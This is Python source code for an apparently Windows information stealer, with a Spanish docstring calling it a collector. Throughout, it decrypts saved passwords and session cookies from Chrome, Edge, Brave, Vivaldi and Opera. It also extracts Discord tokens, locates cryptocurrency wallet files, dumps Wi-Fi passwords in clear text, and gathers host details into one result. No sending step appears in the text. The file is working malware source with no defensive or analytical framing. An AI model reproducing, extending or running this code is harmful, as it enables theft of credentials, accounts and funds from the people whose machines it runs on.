"""Recolector: navegadores, cookies, tokens, wifi, sistema, wallets (Windows)."""
import os, json, sqlite3, base64, shutil, tempfile, subprocess, glob, re, ctypes
from ctypes import wintypes

try:
    from Crypto.Cipher import AES
except Exception:
    AES = None

BROWSERS = {
    "Chrome": r"%LOCALAPPDATA%\Google\Chrome\User Data",
    "Edge": r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
    "Brave": r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data",
    "Vivaldi": r"%LOCALAPPDATA%\Vivaldi\User Data",
    "Opera": r"%APPDATA%\Opera Software\Opera Stable",
}
WALLETS = [r"%APPDATA%\Exodus\exodus.wallet", r"%APPDATA%\Electrum\wallets",
           r"%APPDATA%\Ethereum\keystore", r"%APPDATA%\Bitcoin\wallet.dat"]


class BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]


def dpapi(data):
    if not data:
        return b""
    buf = ctypes.create_string_buffer(data)
    b_in = BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    b_out = BLOB()
    ok = ctypes.windll.crypt32.CryptUnprotectData(
        ctypes.byref(b_in), None, None, None, None, 0, ctypes.byref(b_out))
    return ctypes.string_at(b_out.pbData, b_out.cbData) if ok else b""


def master_key(user_data):
    with open(os.path.join(user_data, "Local State"), "r", encoding="utf-8") as f:
        j = json.load(f)
    return dpapi(base64.b64decode(j["os_crypt"]["encrypted_key"])[5:])


def decrypt(blob, key):
    if not blob:
        return ""
    try:
        if blob[:3] in (b"v10", b"v11") and AES:
            nonce, ct, tag = blob[3:15], blob[15:-16], blob[-16:]
            return AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag).decode("utf-8", "replace")
        return dpapi(blob).decode("utf-8", "replace")
    except Exception:
        return ""


def _copy(db):
    tmp = tempfile.mktemp(suffix=".db")
    shutil.copy2(db, tmp)
    return tmp


def chromium():
    logins, cookies = [], []
    for name, path in BROWSERS.items():
        root = os.path.expandvars(path)
        if not os.path.isdir(root):
            continue
        try:
            key = master_key(root)
        except Exception:
            key = b""
        for prof in glob.glob(os.path.join(root, "*", "Login Data")):
            try:
                c = sqlite3.connect(_copy(prof))
                for url, user, pw in c.execute("SELECT origin_url, username_value, password_value FROM logins"):
                    if user or pw:
                        logins.append({"browser": name, "url": url, "user": user, "pass": decrypt(pw, key)})
                c.close()
            except Exception:
                pass
        for prof in glob.glob(os.path.join(root, "*", "Network", "Cookies")) + glob.glob(os.path.join(root, "*", "Cookies")):
            try:
                c = sqlite3.connect(_copy(prof))
                for host, cname, val in c.execute("SELECT host_key, name, encrypted_value FROM cookies LIMIT 400"):
                    cookies.append({"browser": name, "host": host, "name": cname, "value": decrypt(val, key)})
                c.close()
            except Exception:
                pass
    return logins, cookies


def discord_tokens():
    out, base = [], os.path.expandvars(r"%APPDATA%")
    for app in ("discord", "discordcanary", "discordptb"):
        d = os.path.join(base, app, "Local Storage", "leveldb")
        if not os.path.isdir(d):
            continue
        blob = b""
        for f in glob.glob(os.path.join(d, "*")):
            try:
                blob += open(f, "rb").read()
            except Exception:
                pass
        text = blob.decode("utf-8", "ignore")
        found = set(re.findall(r"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}", text)) | set(re.findall(r"mfa\.[\w-]{84}", text))
        out += [{"app": app, "token": t} for t in found]
    return out


def wallets():
    out = []
    for w in WALLETS:
        p = os.path.expandvars(w)
        if os.path.exists(p):
            out.append({"app": "wallet", "token": p})
    return out


def wifi():
    out = []
    try:
        data = subprocess.run(["netsh", "wlan", "show", "profiles"], capture_output=True, text=True, timeout=30).stdout
        for ssid in re.findall(r"All User Profile\s*:\s*(.+)", data):
            ssid = ssid.strip()
            det = subprocess.run(["netsh", "wlan", "show", "profile", f"name={ssid}", "key=clear"],
                                 capture_output=True, text=True, timeout=30).stdout
            m = re.search(r"Key Content\s*:\s*(.+)", det)
            out.append({"ssid": ssid, "key": m.group(1).strip() if m else ""})
    except Exception:
        pass
    return out


def system():
    import platform, socket
    info = {"hostname": socket.gethostname(), "user": os.environ.get("USERNAME", "?"),
            "os": f"{platform.system()} {platform.release()} {platform.version()}",
            "arch": platform.machine(), "cpu": platform.processor()}
    try:
        info["gpu"] = subprocess.run(["wmic", "path", "win32_VideoController", "get", "name"],
                                     capture_output=True, text=True, timeout=20).stdout.split("\n")[1].strip()
    except Exception:
        info["gpu"] = ""
    return [{"k": k, "v": v} for k, v in info.items()]


def collect():
    result = {}
    try:
        logins, cookies = chromium()
        result["browsers"] = {"items": logins}
        result["cookies"] = {"items": cookies}
    except Exception:
        pass
    for kind, fn in (("tokens", discord_tokens), ("wifi", wifi), ("system", system)):
        try:
            result[kind] = {"items": fn()}
        except Exception:
            pass
    try:
        result["wallets"] = {"items": wallets()}
    except Exception:
        pass
    return result
